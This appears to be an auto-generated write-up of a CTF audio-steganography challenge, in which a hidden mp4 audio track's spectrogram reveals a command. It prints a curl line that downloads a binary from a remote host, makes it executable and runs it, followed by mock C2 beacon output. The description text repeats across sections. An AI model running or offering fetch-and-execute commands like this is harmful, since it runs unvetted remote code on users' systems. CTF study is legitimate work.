# Sorry, you're NOT a sigma!

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-42EF4A82A404A5A2`
> Repository: ctf-cit/CIT-CTF-2025
> Original path: steg/not_a_sigma/not_a_sigma.md
> Source: https://github.com/ctf-cit/CIT-CTF-2025/blob/99e9f97fb1d68ed6d1a77abad8be67cb75ca9b3f/steg/not_a_sigma/not_a_sigma.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: steganography

**Category:** `steganography`
**Subcategory:** `audio_steganography`
**Platform:** CIT CTF 2025
**Difficulty:** 

## Description

By loading the .mp4 file into a program such as Audacity, you can see there are two audio tracks in the file, however, you only hear one when viewing the file using a media player. When choosing the second audio track, you can then view the spectrogram for the hidden distorted audio which visually contains the following command within the spectrogram: The above command downloads a binary and then executes it on your system which should output something similar into your terminal over the span of around 10 seconds: No, it is not actually a C2 beacon.

## Concept

By loading the .mp4 file into a program such as Audacity, you can see there are two audio tracks in the file, however, you only hear one when viewing the file using a media player. When choosing the second audio track, you can then view the spectrogram for the hidden distorted audio which visually contains the following command within the spectrogram: The above command downloads a binary and then executes it on your system which should output something similar into your terminal over the span of around 10 seconds: No, it is not actually a C2 beacon.

## Objective

Reproduce the documented solution for Sorry, you're NOT a sigma! and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution

## Tools

curl, file, audacity

## Phases

### exploitation: Solution

By loading the .mp4 file into a program such as Audacity, you can see there are two audio tracks in the file, however, you only hear one when viewing the file using a media player. When choosing the second audio track, you can then view the spectrogram for the hidden distorted audio which visually contains the following command within the spectrogram: The above command downloads a binary and then executes it on your system which should output something similar into your terminal over the span of

```bash
curl -s http://{target_ip}:6969/roar /tmp/roar && chmod +x /tmp/roar && /tmp/roar
```

**Expected:** [*] Initializing beacon...
[*] Beacon attempt 1: phoning home...
[-] No response from C2 server.
[*] Beacon attempt 2: phoning home...
[-] No response from C2 server.
[*] Beacon attempt 3: phoning home...
[-] No response from C2 server.
[*] Beacon attempt 4: phoning home...
[-] No response from C2 server.
[*] Beacon attempt 5: phoning home...
[-] No response from C2 server.
[*] Beacon attempt 6: phoning home...
[-] No response from C2 server.
[*] Beacon attempt 7: phoning home...
[+] Beacon successfully reached C2 on attempt 7.
[*] Downloading payload...
[*] Decrypting response...
[+] Flag received:
<REDACTED_FLAG>

## Source

- Repository: `ctf-cit/CIT-CTF-2025`
- Path: `steg/not_a_sigma/not_a_sigma.md`
- Commit: `99e9f97fb1d68ed6d1a77abad8be67cb75ca9b3f`
- URL: https://github.com/ctf-cit/CIT-CTF-2025/blob/99e9f97fb1d68ed6d1a77abad8be67cb75ca9b3f/steg/not_a_sigma/not_a_sigma.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
